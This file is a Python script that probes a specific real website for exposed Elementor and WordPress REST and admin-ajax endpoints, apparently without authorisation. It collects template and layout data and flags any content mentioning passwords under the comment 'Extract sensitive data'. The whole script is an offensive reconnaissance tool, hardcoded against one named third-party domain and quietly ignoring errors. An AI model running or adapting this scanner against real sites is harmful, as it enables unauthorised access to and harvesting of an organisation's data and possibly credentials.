#!/usr/bin/env python3
"""
Extract Elementor templates, layouts, and content
"""

import requests
import json
import re
from urllib.parse import urljoin

class ElementorDataExtractor:
    def __init__(self, base_url):
        self.base_url = base_url
        self.session = requests.Session()
        self.templates = []
        
    def extract_templates(self):
        """Extract all Elementor templates"""
        
        template_endpoints = [
            f"{self.base_url}/wp-json/elementor/v1/templates",
            f"{self.base_url}/wp-json/elementor/v1/globals",
            f"{self.base_url}/wp-json/elementor/v1/site-settings",
            f"{self.base_url}/wp-json/elementor/v1/posts",
            f"{self.base_url}/wp-json/elementor/v1/layouts",
        ]
        
        for endpoint in template_endpoints:
            try:
                response = self.session.get(endpoint, timeout=5)
                if response.status_code == 200:
                    data = response.json()
                    self.templates.append({
                        'endpoint': endpoint,
                        'data': data
                    })
                    
                    print(f"[+] Found Elementor data at: {endpoint}")
                    print(f"    Items: {len(data) if isinstance(data, list) else 'Object'}")
                    
                    # Extract sensitive data
                    if isinstance(data, list):
                        for item in data[:3]:  # Show first 3
                            if 'title' in item:
                                print(f"      - {item.get('title', 'Untitled')}")
                            if 'content' in item:
                                content = item['content']
                                if 'password' in content.lower():
                                    print(f"      [!] Potential passwords in content")
                                    
            except Exception as e:
                pass
        
        return self.templates
    
    def extract_layout_builder_data(self):
        """Extract data from Elementor Layout Builder"""
        
        # Try to access layout builder endpoints
        layout_endpoints = [
            f"{self.base_url}/wp-admin/admin-ajax.php?action=elementor_ajax&method=get_document_config",
            f"{self.base_url}/wp-admin/admin-ajax.php?action=elementor_ajax&method=get_layout_data",
            f"{self.base_url}/wp-admin/post.php?action=elementor&post=1",
        ]
        
        layouts = []
        
        for endpoint in layout_endpoints:
            try:
                response = self.session.get(endpoint, timeout=5)
                if response.status_code == 200 and 'elements' in response.text:
                    layouts.append({
                        'endpoint': endpoint,
                        'data': response.text
                    })
                    print(f"[+] Found layout data: {endpoint}")
            except:
                pass
        
        return layouts

# Execute extraction
extractor = ElementorDataExtractor("https://www.tysons.co.ke/properties")
templates = extractor.extract_templates()
layouts = extractor.extract_layout_builder_data()

print(f"\n[+] Total Templates Found: {len(templates)}")
print(f"[+] Total Layouts Found: {len(layouts)}")
